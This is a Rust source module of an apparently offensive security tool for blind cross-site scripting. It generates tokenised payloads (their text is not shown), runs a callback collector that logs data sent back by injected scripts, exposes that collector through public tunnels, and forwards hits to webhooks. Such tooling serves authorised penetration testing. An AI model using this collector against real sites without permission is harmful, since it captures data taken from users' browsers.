//! Blind XSS: tokenised payload generation (polyglot + DOM-snapshot),
//! on-disk token->label persistence, and a self-hosted callback collector.

use crate::{payloads, ui};
use anyhow::Result;
use serde::Serialize;
use std::collections::BTreeMap;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

pub const TOKENS_DB: &str = "blind_xss_tokens.json";
pub const HITS_LOG: &str = "blind_xss_hits.jsonl";

#[derive(Serialize)]
pub struct BlindSet {
    pub token: String,
    pub label: String,
    pub payloads: Vec<String>,
    pub also_try_in_headers: Vec<String>,
    pub token_db: String,
}

pub fn generate(callback: &str, label: &str) -> BlindSet {
    let token = payloads::random_marker(12);
    save_token(&token, label, callback);
    BlindSet {
        payloads: payloads::blind_token(callback, &token),
        token,
        label: label.to_string(),
        also_try_in_headers: vec!["User-Agent".into(), "Referer".into(), "X-Forwarded-For".into()],
        token_db: TOKENS_DB.into(),
    }
}

fn save_token(token: &str, label: &str, callback: &str) {
    let mut db: BTreeMap<String, serde_json::Value> = std::fs::read_to_string(TOKENS_DB)
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default();
    db.insert(
        token.to_string(),
        serde_json::json!({"label": label, "callback_url": callback,
            "generated_unix": std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)}),
    );
    let _ = std::fs::write(TOKENS_DB, serde_json::to_string_pretty(&db).unwrap_or_default());
}

fn lookup_label(path: &str) -> Option<String> {
    let db: BTreeMap<String, serde_json::Value> =
        serde_json::from_str(&std::fs::read_to_string(TOKENS_DB).ok()?).ok()?;
    db.iter()
        .find(|(tok, _)| path.contains(tok.as_str()))
        .and_then(|(_, v)| v.get("label")?.as_str().map(|s| s.to_string()))
}

/// POST a hit notification to a webhook (Slack/Discord/generic JSON:
/// `text` + `content` fields for chat webhooks, full hit under `hit`).
pub async fn notify_webhook(client: &reqwest::Client, webhook: &str, hit: &serde_json::Value) {
    let label = hit.get("matched_label").and_then(|v| v.as_str()).unwrap_or("-");
    let path = hit.get("path").and_then(|v| v.as_str()).unwrap_or("/");
    let text = format!("[xssferret] Blind XSS hit! label={label} path={path}");
    let payload = serde_json::json!({ "text": text, "content": text, "hit": hit });
    match client.post(webhook).header("Content-Type", "application/json").body(payload.to_string())
        .timeout(std::time::Duration::from_secs(10)).send().await {
        Ok(r) if r.status().is_success() => println!("{} webhook notified ({})", ui::tag("*"), r.status()),
        Ok(r) => eprintln!("{} webhook returned {}", ui::e_tag("warn"), r.status()),
        Err(e) => eprintln!("{} webhook notification failed: {e}", ui::e_tag("warn")),
    }
}

fn find_binary(name: &str) -> Option<std::path::PathBuf> {
    let path = std::env::var_os("PATH")?;
    std::env::split_paths(&path).map(|d| d.join(name)).find(|p| p.is_file())
}

/// Extract a public tunnel URL from cloudflared/ngrok/localtunnel output.
pub fn tunnel_url_from_line(line: &str) -> Option<String> {
    for token in line.split(|c: char| c.is_whitespace() || c == '"' || c == '|' || c == '=') {
        let token = token.trim_matches(|c| c == ',' || c == ';');
        if (token.starts_with("https://") || token.starts_with("http://"))
            && (token.contains("trycloudflare.com") || token.contains("ngrok")
                || token.contains(".loca.lt"))
        {
            return Some(token.trim_end_matches('/').to_string());
        }
    }
    None
}

/// Tunnel helpers in `--tunnel auto` preference order:
/// (kind, binary name, args template with {port}, install hint).
/// No auto-download: only binaries already on PATH are spawned.
pub fn tunnel_candidates(port: u16) -> Vec<(&'static str, &'static str, Vec<String>, &'static str)> {
    vec![
        ("cloudflared", "cloudflared",
            vec!["tunnel".into(), "--url".into(), format!("http://localhost:{port}")],
            "install: https://developers.cloudflare.com/cloudflare-one/connections/connect-networks/downloads/ (or: winget install Cloudflare.cloudflared / brew install cloudflared)"),
        ("ngrok", "ngrok",
            vec!["http".into(), port.to_string(), "--log=stdout".into()],
            "install: https://ngrok.com/download (or: winget install ngrok.ngrok / brew install ngrok), then `ngrok config add-authtoken <token>`"),
        ("localtunnel", "lt",
            vec!["--port".into(), port.to_string()],
            "install: npm install -g localtunnel (provides the `lt` binary)"),
    ]
}

/// Spawn a tunnel helper exposing the local collector, printing the
/// public callback URL when it appears. `kind` is `cloudflared`,
/// `ngrok`, `localtunnel`, or `auto` (try each installed helper in
/// that order). Nothing is downloaded: a missing binary prints
/// install instructions and the collector still runs locally.
pub fn spawn_tunnel(kind: &str, port: u16) -> Option<tokio::process::Child> {
    let candidates = tunnel_candidates(port);
    let wanted: Vec<_> = if kind == "auto" {
        candidates.iter().collect()
    } else {
        candidates.iter().filter(|(k, _, _, _)| *k == kind).collect()
    };
    if wanted.is_empty() {
        eprintln!("{} unknown --tunnel '{kind}' (use auto, cloudflared, ngrok or localtunnel); collector runs without a tunnel",
            ui::e_tag("warn"));
        return None;
    }
    for (name, bin_name, args, install) in &wanted {
        let Some(bin) = find_binary(bin_name) else {
            if kind != "auto" {
                eprintln!("{} --tunnel {kind}: '{bin_name}' not found on PATH.", ui::e_tag("warn"));
                eprintln!("  {install}");
                eprintln!("  then re-run, or expose manually: {bin_name} {} -- collector keeps running locally on port {port}",
                    args.join(" "));
            }
            continue;
        };
        if kind == "auto" {
            println!("{} --tunnel auto: using {name} ({})", ui::tag("*"), bin.display());
        }
        println!("{} starting tunnel: {} {}", ui::tag("*"), bin.display(), args.join(" "));
        match tokio::process::Command::new(&bin).args(args)
            .stdout(std::process::Stdio::piped()).stderr(std::process::Stdio::piped())
            .kill_on_drop(true).spawn()
        {
            Ok(mut child) => {
                for stream in [child.stdout.take().map(|s| Box::new(s) as Box<dyn tokio::io::AsyncRead + Unpin + Send>),
                               child.stderr.take().map(|s| Box::new(s) as Box<dyn tokio::io::AsyncRead + Unpin + Send>)]
                    .into_iter().flatten()
                {
                    tokio::spawn(async move {
                        use tokio::io::AsyncBufReadExt;
                        let mut lines = tokio::io::BufReader::new(stream).lines();
                        let mut announced = false;
                        while let Ok(Some(line)) = lines.next_line().await {
                            if !announced {
                                if let Some(url) = tunnel_url_from_line(&line) {
                                    println!("{} tunnel up: {}", ui::tag("+"), ui::cyan(&url));
                                    println!("{} use as blind callback: xssferret blind --callback {url} --label <field>", ui::tag("+"));
                                    announced = true;
                                }
                            }
                        }
                    });
                }
                return Some(child);
            }
            Err(e) => {
                eprintln!("{} could not start {bin_name}: {e}{}", ui::e_tag("warn"),
                    if kind == "auto" { "; trying the next tunnel helper" }
                    else { "; collector runs without a tunnel" });
                continue;
            }
        }
    }
    if kind == "auto" {
        eprintln!("{} --tunnel auto: no tunnel helper found on PATH (tried cloudflared, ngrok, lt/localtunnel).",
            ui::e_tag("warn"));
        for (_, _, _, install) in &candidates {
            eprintln!("  {install}");
        }
        eprintln!("  collector keeps running locally on port {port}; expose it with any tunnel and use that URL as the callback");
    }
    None
}

/// Minimal HTTP collector: logs GET/POST hits (with token->label lookup)
/// to blind_xss_hits.jsonl, optionally POSTs each hit to `--webhook`,
/// and replies with a JS no-op. No built-in tunnel: expose it yourself,
/// e.g. `cloudflared tunnel --url http://localhost:8000` or ngrok, and
/// use that public URL as the blind callback.
pub async fn listen(host: &str, port: u16, webhook: Option<String>, tunnel: Option<String>) -> Result<()> {
    let listener = tokio::net::TcpListener::bind((host, port)).await?;
    let client = reqwest::Client::new();
    println!("{} Blind XSS collector listening on {} (hits -> {HITS_LOG}, tokens -> {TOKENS_DB})", ui::tag("*"), ui::bold(&format!("{host}:{port}")));
    if let Some(w) = &webhook { println!("{} webhook notifications -> {w}", ui::tag("*")); }
    // keep the tunnel child alive for the collector's lifetime
    let _tunnel_child = tunnel.as_deref().and_then(|kind| spawn_tunnel(kind, port));
    println!("{} Ctrl+C to stop", ui::dim("[*]"));
    loop {
        let (mut sock, addr) = listener.accept().await?;
        let (client, webhook) = (client.clone(), webhook.clone());
        tokio::spawn(async move {
            let mut buf = vec![0u8; 65536];
            let n = sock.read(&mut buf).await.unwrap_or(0);
            let raw = String::from_utf8_lossy(&buf[..n]).to_string();
            let mut parts = raw.splitn(2, "\r\n\r\n");
            let head = parts.next().unwrap_or("");
            let body = parts.next().unwrap_or("");
            let path = head
                .lines()
                .next()
                .and_then(|l| l.split_whitespace().nth(1))
                .unwrap_or("/")
                .to_string();
            let label = lookup_label(&path);
            let hit = serde_json::json!({
                "time_unix": std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0),
                "path": path, "client_ip": addr.ip().to_string(),
                "matched_label": label, "body": body.chars().take(5000).collect::<String>(),
                "headers": head.lines().skip(1).collect::<Vec<_>>(),
            });
            println!("{} {} from {}{}", ui::tag("HIT"), hit["path"], addr.ip(),
                label.as_ref().map(|l| format!(" (label: {l})")).unwrap_or_default());
            use std::io::Write;
            if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(HITS_LOG) {
                let _ = writeln!(f, "{hit}");
            }
            if let Some(w) = &webhook {
                notify_webhook(&client, w, &hit).await;
            }
            let _ = sock
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Type: application/javascript\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 5\r\n\r\n// ok")
                .await;
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn parses_tunnel_urls() {
        assert_eq!(
            tunnel_url_from_line("|  https://foo-bar.trycloudflare.com  |").as_deref(),
            Some("https://foo-bar.trycloudflare.com"));
        assert_eq!(
            tunnel_url_from_line(r#"lvl=info msg="started tunnel" url=https://abc.ngrok-free.app"#).as_deref(),
            Some("https://abc.ngrok-free.app"));
        assert!(tunnel_url_from_line("no url here").is_none());
        assert_eq!(
            tunnel_url_from_line("your url is: https://tame-pandas-jump.loca.lt").as_deref(),
            Some("https://tame-pandas-jump.loca.lt"));
        // auto preference order: cloudflared, ngrok, localtunnel
        let kinds: Vec<&str> = tunnel_candidates(8000).iter().map(|c| c.0).collect();
        assert_eq!(kinds, vec!["cloudflared", "ngrok", "localtunnel"]);
    }
}
